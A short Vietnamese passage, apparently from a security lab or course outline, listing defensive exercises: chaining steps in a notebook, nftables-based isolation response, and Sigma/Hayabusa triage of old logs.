  trong notebook bằng `chain()` (KB5), phản ứng cách ly bằng nftables (KB4), triage Sigma/Hayabusa
  trên log cũ (KB7).
